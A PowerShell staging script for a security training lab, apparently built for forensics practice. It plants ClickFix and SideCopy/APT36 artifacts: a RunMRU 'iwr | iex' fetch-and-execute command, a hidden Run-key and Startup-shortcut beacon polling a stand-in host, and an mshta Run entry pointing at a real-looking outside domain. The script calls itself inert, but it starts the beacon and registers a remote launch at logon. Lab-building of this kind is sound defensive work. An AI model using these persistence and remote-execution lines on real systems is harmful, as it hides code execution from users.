# =============================================================================
# BsidesLab - user-context staging, run as the analyst user at each logon.
# Plants the ClickFix/SideCopy artifacts that must live in the user hive, and
# arms the Explorer-parented beacon. Inert throughout.
# =============================================================================
$ErrorActionPreference = 'Continue'
$LAB   = 'C:\ProgramData\bsideslab'
$UHOME = $env:USERPROFILE
$startup = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup"
New-Item -ItemType Directory -Force -Path `
  "$UHOME\Downloads","$UHOME\AppData\Local\Temp",`
  "$env:APPDATA\Microsoft\Excel\XLSTART",$startup -EA SilentlyContinue | Out-Null

# ---- ClickFix: RunMRU forensic evidence (the pasted Win+R command) ----------
$mru = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'
New-Item -Path $mru -Force | Out-Null
$cf = 'powershell -w h -nop -c "iwr http://cdn-update-sync.example/s.ps1 | iex" # I am not a robot - Verification ID 4821\1'
Set-ItemProperty $mru -Name 'a' -Value $cf
Set-ItemProperty $mru -Name 'MRUList' -Value 'a'
Copy-Item "$LAB\samples\clickfix\s.ps1"       "$UHOME\AppData\Local\Temp\s.ps1" -Force -EA SilentlyContinue
Copy-Item "$LAB\samples\clickfix\verify.html" "$UHOME\AppData\Local\Temp\verify.html" -Force -EA SilentlyContinue

# ---- ClickFix beacon: dropped as a Startup shortcut so Explorer launches it
# at logon (parent = explorer.exe). Also arm HKCU Run as persistence evidence.
$run = 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'
$beaconArgs = '-w hidden -nop -c "while($true){try{iwr http://cdn-update-sync.example/b/syncsvc.bin -UseBasicParsing|Out-Null}catch{};Start-Sleep 60}"'
Set-ItemProperty $run -Name 'SyncSvc' -Value "powershell.exe $beaconArgs" -EA SilentlyContinue
$lnk = "$startup\SyncCheck.lnk"
if (-not (Test-Path $lnk)) {
  $w = New-Object -ComObject WScript.Shell
  $s = $w.CreateShortcut($lnk)
  $s.TargetPath = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
  $s.Arguments  = $beaconArgs
  $s.WindowStyle = 7
  $s.Save()
}
# Start one beacon now so the lab is hot on this very first logon too.
if (-not (Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -EA SilentlyContinue |
          Where-Object { $_.CommandLine -like '*syncsvc.bin*' })) {
  # launch via the Explorer shell so the beacon's parent is explorer.exe (as in a real ClickFix paste)
  Start-Process explorer.exe -ArgumentList "`"$lnk`"" -EA SilentlyContinue
}

# ---- SideCopy / APT36 user artifacts ---------------------------------------
Copy-Item "$LAB\samples\sidecopy\*" "$UHOME\Downloads\" -Force -EA SilentlyContinue
Set-ItemProperty $run -Name 'WindowsUpdater' `
  -Value 'mshta.exe https://revivelife.in/assets/js/support/i/index.php' -EA SilentlyContinue
Copy-Item "$LAB\samples\sidecopy\Imp message from dgms.xlam" `
  "$env:APPDATA\Microsoft\Excel\XLSTART\dgms.xlam" -Force -EA SilentlyContinue
